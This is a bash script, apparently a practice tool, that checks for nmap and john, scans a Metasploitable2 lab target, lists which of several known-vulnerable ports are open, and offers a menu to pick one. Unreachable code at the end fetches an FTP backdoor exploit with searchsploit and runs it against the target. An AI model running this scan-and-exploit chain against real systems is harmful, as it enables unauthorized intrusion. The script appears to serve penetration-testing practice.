#!/bin/bash

# checking tools
setupTool (){
	local setup=("nmap" "john")
	local code=0  
	
	for p in "${setup[@]}";do
  		if ! command -v "$p" >/dev/null 2>&1; then
    			echo "ERROR: $p not found. Install : sudo apt install $p"
    			code=1
  		fi
	done
	
	if [ "$code" -eq 1 ]; then
  		echo "Please install these tools before"
		exit 3
	else
		echo "Tools are already set. Let exploit!!"
		echo "
		
░░░░░░░░░░░░░░░░░░░░░░█████████
░░███████░░░░░░░░░░███▒▒▒▒▒▒▒▒███
░░█▒▒▒▒▒▒█░░░░░░░███▒▒▒▒▒▒▒▒▒▒▒▒▒███
░░░█▒▒▒▒▒▒█░░░░██▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░░░░█▒▒▒▒▒█░░░██▒▒▒▒▒██▒▒▒▒▒▒██▒▒▒▒▒███
░░░░░█▒▒▒█░░░█▒▒▒▒▒▒████▒▒▒▒████▒▒▒▒▒▒██
░░░█████████████▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░░░█▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒▒▒▒▒▒██
░██▒▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒██▒▒▒▒▒▒▒▒▒▒██▒▒▒▒██
██▒▒▒███████████▒▒▒▒▒██▒▒▒▒▒▒▒▒██▒▒▒▒▒██
█▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒████████▒▒▒▒▒▒▒██
██▒▒▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░█▒▒▒███████████▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░██▒▒▒▒▒▒▒▒▒▒████▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒█
░░████████████░░░█████████████████

" 
	fi
}
#Port scanning
portScan(){
local IP="$1"
if [[ -f "./nmap-list.txt"  ]]  ; then
        read -p "You had done an nmap scan. Do you want to scan this network again? (y/n) : " $REPLY
        if [[ $REPLY == "y" || $REPLY == "Y" ]];then
                #nmap result to file
		sudo nmap -sS -T5- "$IP" -o "nmap-list.txt" 1>/dev/null
        else
		echo "Use the orignal file."
	fi
else #have no nmap-list.txt
	sudo nmap -sS -T5- "$IP" -o "nmap-list.txt" 1>/dev/null

fi
}

# Main
setupTool

read -p "Input your target ip (metaspoilable2 : 192.168.132.129): " ip_target
IP="${ip_target:-192.168.132.129}"
if ping -c 1 -W 1 "$IP" > /dev/null;then
	echo "Target is alive" 
	portScan "$IP"
	echo
else
	echo "Not Alive"
	exit 1
fi


echo "Nmap result:"
ports=(21 22 6667 1524)
file="nmap-list.txt"
for i in "${!ports[@]}"; do
  	p=${ports[$i]}
	if grep -E -q "^${p}/tcp[[:space:]]+open" "$file" 2>/dev/null; then
    		result=$(grep -E "^${p}/tcp[[:space:]]+open" "$file" | head -n1)
		echo "$result is open"
 	 fi
done
echo "-----------------------"

PS3="Select port to exploit: "
select choice in "${ports[@]}" "Quit"; do
  case "$choice" in
    21)   echo "21"; break ;;
    22)   echo "22"; break ;;
    6667) echo "6667"; break ;;
    1524) echo "1524"; break ;;
    "Quit") echo "Exit"; break ;;
    *)    echo "Select wrong choice: $REPLY";;  
  esac
done


exit 0
if sudo nmap -sS -O "$IP" 2>/dev/null | grep -qE '21/tcp\s+open'; then
  echo "OK: FTP port 21 is OPEN on $IP"
else
  echo "FTP not open on $IP"
  exit 2
fi

searchsploit ftp backdoor |grep ".*\.py$"|tr -s ' '|cut -d ' ' -f8 | xargs searchsploit -m
python2 49757.py "$IP"

